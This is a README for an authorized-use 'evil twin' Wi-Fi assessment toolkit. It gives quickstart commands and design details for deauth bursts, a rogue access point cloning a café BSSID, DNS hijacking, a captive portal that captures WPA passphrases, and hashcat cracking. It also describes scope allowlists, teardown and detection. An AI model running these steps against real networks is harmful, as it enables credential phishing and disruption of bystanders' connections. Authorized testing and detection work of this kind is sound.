# t16 — Evil Twin Wi-Fi Assessment Kit

Authorized-use toolkit for a coffee-shop style wireless assessment. Everything is
scope-gated, every script is dry-run by default, and cleanup is a first-class step.

> Scope assumption: an isolated lab VM / engagement laptop with written authorization
> for the listed BSSIDs and SSIDs. `config/scope.conf` enforces that list.

## Contents

```
bin/
  deauth.sh            mdk4/aireplay-ng wrapper — allowlisted BSSID, pulsed (not continuous)
  fakeap.sh            hostapd + dnsmasq config generator / launcher, same-SSID rogue AP
  portal.sh            starts captive portal, DNS + HTTP hijack rules, HTTPS handling
  crack.sh             hashcat -m 22000 wrapper (hcxpcapngtool conversion) + demo wordlist
  teardown.sh          kills processes, removes tagged iptables rules, restores iface/services
  detect.sh            read-only client forensics: duplicate SSID, beacon jitter, DNS, TLS
  lib/common.sh        scope enforcement, dry-run, logging, iptables bookkeeping
config/
  scope.conf           THE allowlist — empty by default, edit per engagement
  templates/           hostapd.conf.tmpl, dnsmasq.conf.tmpl
portal/
  portal_server.py     threaded HTTP portal, records valid WPA-PSK submissions
  templates/           login.html, success.html (offline, no external assets)
  captures/            default capture dir (launcher uses the run dir instead)
wordlists/
  sample-top.txt       tiny demo dictionary, not a real engagement wordlist
docs/DETECTION.md      how to tell you are being attacked (client + WIDS side)
runs/                  timestamped run dirs: configs, logs, captures, iptables.rules
```

## Requirements

Linux, Bash 4+, root for `--go` on radio/firewall actions. Tools are checked at
run time and only required when the corresponding action is live:

| Tool | Used by | Notes |
|---|---|---|
| `hostapd`, `dnsmasq` | fakeap.sh | AP + DHCP/DNS |
| `mdk4` or `aireplay-ng` | deauth.sh | mdk4 preferred, aireplay fallback |
| `airodump-ng` | deauth.sh `--scan` | passive candidate discovery |
| `iptables` | portal.sh, teardown.sh | rules tagged `EVILTWIN-T16` |
| `python3` | portal, beacon analysis | stdlib only |
| `hashcat`, `hcxpcapngtool` | crack.sh | 22000 format |
| `tshark`, `iw`, `nmcli`, `openssl`, `dig` | detect.sh | optional, degraded gracefully |

`bin/*.sh` print the exact commands in dry-run even when the tools are not installed,
so you can preview on a workstation.

## Configure scope first

```bash
$EDITOR config/scope.conf
```

```bash
ENGAGEMENT_ID="ACME-CAFE-2026-03"
AUTHORIZATION_REF="SOW-2026-031, signed 2026-03-01"
ALLOWED_BSSIDS=( "de:ad:be:ef:00:01" )
ALLOWED_SSIDS=( "Cafe-Free-WiFi" )
```

Nothing deauths or clones a BSSID that is not in `ALLOWED_BSSIDS`. An empty list
makes the radio scripts refuse to run. Wildcards (`aa:bb:cc:*`) are accepted but
logged as a warning; prefer exact BSSIDs.

## Quickstart (dry-run everywhere)

```bash
cd /root/Desktop/offsec-skill/runs/t16

# 0) see it all without touching anything
bin/deauth.sh --iface wlan0mon --scan
bin/fakeap.sh --iface wlan0 --ssid "Cafe-Free-WiFi" --channel 6
bin/portal.sh --iface wlan0 --gateway 10.0.0.1 --ssid "Cafe-Free-WiFi"
bin/crack.sh --cap /path/to/handshake.cap

# 1) find the authorized AP (passive, 20 s), then look at the allowlist match
sudo bin/deauth.sh --iface wlan0mon --scan --go

# 2) single deauth pulse at one client (default: one 2 s burst, then stop)
sudo bin/deauth.sh --iface wlan0mon --bssid de:ad:be:ef:00:01 --channel 6 \
     --client aa:bb:cc:dd:ee:ff --go

# 3) rogue AP with the same SSID, stronger TX, cloned BSSID
sudo bin/fakeap.sh --iface wlan0 --ssid "Cafe-Free-WiFi" --channel 6 \
     --clone-bssid de:ad:be:ef:00:01 --txpower 20 --go
#    rendered configs + pid files are under the printed run dir

# 4) captive portal + hijack (reuse the fakeap run dir)
sudo bin/portal.sh --iface wlan0 --gateway 10.0.0.1 --ssid "Cafe-Free-WiFi" \
     --run-dir runs/current --go
#    client opens any http URL -> 302 -> http://10.0.0.1/login
#    captures: <run-dir>/captures/wpa_psk_captures.jsonl

# 5) offline cracking of a capture you obtained separately
sudo bin/crack.sh --cap /path/to/handshake.cap --wordlist wordlists/sample-top.txt --go

# 6) always clean up
sudo bin/teardown.sh --go --run-dir runs/current
```

`runs/current` is a symlink to the last run dir; it is only updated on live runs.

## Script details

### deauth.sh

* Scope check runs before tool selection: unknown BSSID = hard refusal.
* Default is **one pulsed burst** (`--pulse 1`, 2 s). `--pulse` is capped at 20.
* `--continuous` exists but is capped by `--max-seconds` (default 60, max 600)
  and prints the cap.
* Without `--client` the deauth is broadcast; this is announced as a warning.
* `--scan` only reads beacons via `airodump-ng` and prints allowlisted candidates.
* `--monitor` changes the interface type; the original type is recorded and restored
  by `teardown.sh`.

### fakeap.sh

* Renders `hostapd.conf` and `dnsmasq.conf` from `config/templates/` into the run dir.
* `--open` (default) or `--wpa2 --passphrase`. Open matches most café guest Wi-Fi.
* `--clone-bssid` requires the BSSID to be in scope; the original MAC is restored
  by teardown.
* dnsmasq answers **every** A/AAAA query with the gateway (`address=/#/<gw>`) and
  hands out itself as DHCP option 3/6. No upstream DNS, no forwarding.
* `--take-dns` stops `systemd-resolved` if UDP/53 is busy; teardown restarts it.
* TX power is pinned with `iw ... set txpower fixed <dbm*100>`.

### portal.sh / portal_server.py

* iptables rules are tagged `EVILTWIN-T16` and written to `<run-dir>/iptables.rules`
  so teardown can delete exactly what was added.
* UDP/53 from clients is redirected to local dnsmasq (catches hardcoded resolvers).
* TCP/80 is redirected to the portal. TCP/443 is rejected with an immediate reset
  (`--https-mode reject`, default) because there is no TLS interception; clients
  fall back to the HTTP captive-portal probe. `redirect` and `ignore` exist for
  completeness but are worse.
* `--no-isolate` skips the FORWARD REJECT rule. Isolation is on by default so the
  fake AP never becomes a real internet gateway.
* The login page has no external assets and posts to `/login`. A passphrase is
  accepted if it is 8–63 chars or 64 hex (WPA-PSK rules). Invalid input is re-prompted.
* Captures are JSONL, mode 0600:

```json
{"ts":"2026-12-03T12:00:00+00:00","engagement":"ACME-CAFE-2026-03",
 "ssid":"Cafe-Free-WiFi","client_ip":"10.0.0.23","user_agent":"...",
 "passphrase":"...","length":11,"sha256":"...","source":"captive-portal",
 "capture_index":1}
```

* `--banner` adds a visible "AUTHORIZED SECURITY TEST" notice to the page.

### crack.sh

* `.cap`/`.pcapng` → `hcxpcapngtool -o handshake.22000`, then `hashcat -m 22000`.
* Dictionary (default `wordlists/sample-top.txt`) or `--mask "?d?d?d?d?d?d?d?d"`.
* Potfile/outfile live in the run dir; `--show` prints recovered keys.
* The portal already gives you the PSK directly; use crack.sh for handshakes or
  PMKID captures obtained through other authorized means, or to test dictionary
  strength of the captured PSK offline.

### teardown.sh

1. TERM (then KILL) portal, hostapd and dnsmasq — only PIDs whose `/proc` cmdline
   matches the run dir.
2. Delete every rule recorded in `iptables.rules`, repeating to remove duplicates;
   report any leftover `EVILTWIN-T16` rules.
3. Delete the gateway IP, restore the saved MAC and link type (monitor → managed).
4. Restart `systemd-resolved` if it was stopped; `--restore-nm` restarts
   NetworkManager.
5. Keep captures by default; `--purge-captures` is the explicit destructive switch.

### detect.sh

Read-only. Duplicate-SSID and locally-administered-MAC checks, optional beacon
interval capture (tshark) with jitter statistics, resolver/wildcard-DNS probe,
captive-portal probe, and TLS chain inspection. See `docs/DETECTION.md` for the
full playbook.

## Safety model

* **Dry-run default** — every action script requires an explicit `--go`.
* **Allowlist** — BSSIDs (and optionally SSIDs) must match `config/scope.conf`.
* **Pulse caps** — deauth cannot run unbounded; continuous mode has a hard timeout.
* **Containment** — no IP forwarding/NAT is configured; FORWARD is rejected.
* **Exact cleanup** — firewall rules are recorded as they are installed.
* **Evidence retention** — teardown preserves captures unless explicitly purged.
* **No tool auto-install** — missing dependencies are reported, never fetched.

## Limitations

* No HTTPS interception: portal phishing works over HTTP; 443 is reset. Clients with
  HSTS-only browsing may see errors instead of the portal.
* 802.11w/PMF and WPA3-SAE clients will not fall for deauth-to-open-AP tricks; the
  deauth wrapper may appear to do nothing against PMF.
* Beacon jitter detection is heuristic; virtualization and power save shift the numbers.
* `detect.sh` needs the interface in monitor mode for beacon capture and root for tshark.

Deploy only on BSSIDs/SSIDs named in the signed scope, keep captures on the engagement
device, and hand them to the client through the agreed evidence channel.
